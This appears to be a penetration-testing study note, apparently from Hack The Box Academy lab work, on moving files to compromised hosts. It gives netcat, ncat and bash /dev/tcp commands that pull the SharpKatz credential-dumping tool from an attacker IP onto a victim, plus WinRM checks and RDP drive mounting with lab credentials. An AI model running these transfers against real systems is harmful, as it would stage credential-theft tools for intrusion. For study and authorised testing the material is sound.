---
id: 1db46458-aa49-4a79-98d1-45292611af7a
created: 2026-04-28T02:16:57
---

# TOC
- [[#Netcat|Netcat]]
- [[#FT c nc && ncat|FT c nc && ncat]]
  - [[#FT c nc && ncat#netcat|netcat]]
  - [[#ncat|ncat]]
  - [[#Compromised machine|Compromised machine]]
  - [[#if no nc/ncat|if no nc/ncat]]
- [[#Powershell FT|Powershell FT]]
  - [[#Powershell remoting|Powershell remoting]]
- [[#RDP|RDP]]
  - [[#Mounting|Mounting]]
  - [[#host win|host win]]

# Netcat
+ r/w using `TCP/UDP`

# FT c `nc` && `ncat`
+ start `nc` on compromised machine (listen c `-l`, port `-p 8000`)

## netcat
```bash
    victim@target:~$ nc -l -p 8000 > SharpKatz.exe
```
- `-q 0` closes connection once file transfer is complete (`nc`)

### Attack host
`nc -q 0 192.168.49.128 8000 < SharpKatz.exe`

### send file as input
`sudo nc -l -p 443 -q 0 < SharpKatz.exe`

## ncat
```bash
victim@target:~$ ncat -l -p 8000 --recv-only > SharpKatz.exe
```
- `--recv-only` closes connection once file transfer is complete (`ncat`)

### Attack host
`ncat --send-only 192.168.49.128 8000 < SharpKatz.exe`

### send file as input
`nc 192.168.49.128 443 > SharpKatz.exe`

## Compromised machine
```bash
victim@target:~$ ncat 192.168.49.128 443 --recv-only > SharpKatz.exe
```
```bash
victim@target:~$ nc 192.168.49.128 443 > SharpKatz.exe
```

## if no nc/ncat
- bash supports r/w on `/dev/TCP/`

`cat < /dev/tcp/192.168.49.128/443 > SharpKatz.exe`

# Powershell FT
## Powershell remoting
- `WinRM`

%% check (`Evil-WinRM`) %%
- exec scripts on remote computer using PS sessions
- creates `HTTP` (TCP/5985) && `HTTPS` (TCP/5986) listener
- need admin access / member of `Remote Mgmt Users` have explicit permissions for remoting

### Confirm 5985 is open
```powershell
PS C:\htb> Test-NetConnection -ComputerName DATABASE01 -Port 5985

ComputerName     : DATABASE01
RemoteAddress    : 192.168.1.101
RemotePort       : 5985
InterfaceAlias   : Ethernet0
SourceAddress    : 192.168.1.100
TcpTestSucceeded : True
```
# RDP
- `xfreedp` / `rdesktop` -> linux

%% allow copy from target to RDP %%
%% can mount local resource on target RDP server. %%
%% can be used to expose local folder in remote RDP session %%

## Mounting
### rdesktop
```bash
biscuitrescue@htb[/htb]$ rdesktop 10.10.10.132 -d HTB -u administrator -p 'Password0@' -r disk:linux='/home/user/rdesktop/files'
```
### xfreerdp
```bash
biscuitrescue@htb[/htb]$ xfreerdp /v:10.10.10.132 /d:HTB /u:administrator /p:'Password0@' /drive:linux,/home/plaintext/htb/academy/filetransfer
```
## host win
- use `\\tsclient\\`
- use `mstsc.exe`
